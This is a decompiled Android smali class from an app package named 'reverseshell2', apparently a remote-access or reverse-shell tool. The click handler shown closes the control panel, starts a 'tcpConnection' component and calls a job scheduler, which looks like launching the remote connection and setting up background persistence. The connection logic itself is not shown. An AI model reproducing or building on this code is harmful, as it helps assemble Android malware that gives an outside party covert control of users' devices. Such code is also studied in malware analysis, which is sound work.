.class Lcom/example/reverseshell2/controlPanel$2;
.super Ljava/lang/Object;
.source "controlPanel.java"

# interfaces
.implements Landroid/view/View$OnClickListener;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/example/reverseshell2/controlPanel;->onCreate(Landroid/os/Bundle;)V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# instance fields
.field final synthetic this$0:Lcom/example/reverseshell2/controlPanel;


# direct methods
.method constructor <init>(Lcom/example/reverseshell2/controlPanel;)V
    .locals 0

    .line 33
    iput-object p1, p0, Lcom/example/reverseshell2/controlPanel$2;->this$0:Lcom/example/reverseshell2/controlPanel;

    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public onClick(Landroid/view/View;)V
    .locals 1

    .line 36
    iget-object p1, p0, Lcom/example/reverseshell2/controlPanel$2;->this$0:Lcom/example/reverseshell2/controlPanel;

    invoke-virtual {p1}, Lcom/example/reverseshell2/controlPanel;->finish()V

    .line 37
    new-instance p1, Lcom/example/reverseshell2/tcpConnection;

    iget-object v0, p0, Lcom/example/reverseshell2/controlPanel$2;->this$0:Lcom/example/reverseshell2/controlPanel;

    invoke-virtual {v0}, Lcom/example/reverseshell2/controlPanel;->getApplicationContext()Landroid/content/Context;

    move-result-object v0

    invoke-direct {p1, v0}, Lcom/example/reverseshell2/tcpConnection;-><init>(Landroid/content/Context;)V

    invoke-virtual {p1}, Lcom/example/reverseshell2/tcpConnection;->start()V

    .line 38
    new-instance p1, Lcom/example/reverseshell2/functions;

    iget-object v0, p0, Lcom/example/reverseshell2/controlPanel$2;->this$0:Lcom/example/reverseshell2/controlPanel;

    invoke-virtual {v0}, Lcom/example/reverseshell2/controlPanel;->getApplicationContext()Landroid/content/Context;

    move-result-object v0

    invoke-direct {p1, v0}, Lcom/example/reverseshell2/functions;-><init>(Landroid/content/Context;)V

    iget-object v0, p0, Lcom/example/reverseshell2/controlPanel$2;->this$0:Lcom/example/reverseshell2/controlPanel;

    invoke-virtual {v0}, Lcom/example/reverseshell2/controlPanel;->getApplicationContext()Landroid/content/Context;

    move-result-object v0

    invoke-virtual {p1, v0}, Lcom/example/reverseshell2/functions;->jobScheduler(Landroid/content/Context;)V

    return-void
.end method
